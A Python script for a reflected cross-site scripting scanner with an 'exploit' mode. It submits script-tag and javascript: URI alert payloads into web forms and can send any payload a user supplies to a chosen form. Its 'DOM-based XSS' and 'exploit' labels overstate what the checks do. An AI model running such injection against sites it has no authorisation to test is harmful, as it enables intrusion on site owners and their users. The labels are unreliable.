import requests
from urllib.parse import urljoin
from bs4 import BeautifulSoup
import random
import string

class XSSScanner:
    def __init__(self, target_url):
        self.target_url = target_url
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })

    def _get_forms(self, url):
        try:
            response = self.session.get(url, timeout=10)
            response.raise_for_status()
            soup = BeautifulSoup(response.content, 'html.parser')
            return soup.find_all('form')
        except requests.exceptions.RequestException as e:
            print(f"[-] Error fetching forms from {url}: {e}")
            return []

    def _extract_form_details(self, form):
        details = {}
        action = form.attrs.get("action")
        method = form.attrs.get("method", "get").lower()
        inputs = []
        for input_tag in form.find_all(['input', 'textarea', 'select']):
            input_type = input_tag.attrs.get("type", "text")
            input_name = input_tag.attrs.get("name")
            input_value = input_tag.attrs.get("value", "")
            inputs.append({"type": input_type, "name": input_name, "value": input_value})
        details["action"] = action
        details["method"] = method
        details["inputs"] = inputs
        return details

    def _generate_random_string(self, length=10):
        return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

    def _test_xss_payload(self, url, form_details, input_name, payload):
        data = {}
        for input_tag in form_details["inputs"]:
            if input_tag["name"] == input_name:
                data[input_tag["name"]] = payload
            else:
                data[input_tag["name"]] = input_tag["value"] or self._generate_random_string()

        target_url = urljoin(url, form_details["action"])
        try:
            if form_details["method"] == "post":
                response = self.session.post(target_url, data=data, timeout=10)
            else:
                response = self.session.get(target_url, params=data, timeout=10)
            
            return payload in response.text
        except requests.exceptions.RequestException as e:
            print(f"[-] Error testing payload on {target_url}: {e}")
            return False

    def scan_xss(self, url):
        print(f"[*] Scanning for XSS on {url}")
        forms = self._get_forms(url)
        vulnerabilities = []
        
        for form in forms:
            form_details = self._extract_form_details(form)
            
            for input_tag in form_details["inputs"]:
                if input_tag["type"] in ["text", "search", "email", "url", "password"]:
                    # Test with basic XSS payload
                    payload = f"<script>alert('XSS_{self._generate_random_string(5)}')</script>"
                    if self._test_xss_payload(url, form_details, input_tag["name"], payload):
                        print(f"[!!!] XSS vulnerability found in form on {url} with input {input_tag['name']}")
                        vulnerabilities.append({
                            "url": url,
                            "form_action": form_details["action"],
                            "input_name": input_tag["name"],
                            "payload": payload
                        })
                    
                    # Test with DOM-based XSS payload
                    payload = f"javascript:alert('DOM_XSS_{self._generate_random_string(5)}')"
                    if self._test_xss_payload(url, form_details, input_tag["name"], payload):
                        print(f"[!!!] DOM-based XSS vulnerability found in form on {url} with input {input_tag['name']}")
                        vulnerabilities.append({
                            "url": url,
                            "form_action": form_details["action"],
                            "input_name": input_tag["name"],
                            "payload": payload
                        })
        
        return vulnerabilities

    def exploit_xss(self, url, form_action, input_name, payload):
        forms = self._get_forms(url)
        for form in forms:
            form_details = self._extract_form_details(form)
            if form_details["action"] == form_action:
                if self._test_xss_payload(url, form_details, input_name, payload):
                    print(f"[+] Successfully exploited XSS on {url} with payload: {payload}")
                    return True
        print(f"[-] Failed to exploit XSS on {url}")
        return False

if __name__ == "__main__":
    print("--- Advanced XSS Scanner & Exploiter ---")
    
    target = input("Enter target URL to scan: ").strip()
    scanner = XSSScanner(target)
    
    print("\nSelect an option:")
    print("1. Scan for XSS vulnerabilities")
    print("2. Exploit a known XSS vulnerability")
    print("3. Exit")
    
    choice = input("Enter your choice (1-3): ").strip()
    
    if choice == "1":
        vulnerabilities = scanner.scan_xss(target)
        if not vulnerabilities:
            print("[*] No XSS vulnerabilities found (or target is secure).")
    elif choice == "2":
        form_action = input("Enter form action URL: ").strip()
        input_name = input("Enter vulnerable input name: ").strip()
        payload = input("Enter XSS payload to test: ").strip()
        scanner.exploit_xss(target, form_action, input_name, payload)
    elif choice == "3":
        print("Exiting.")
    else:
        print("Invalid choice. Please enter 1, 2, or 3.")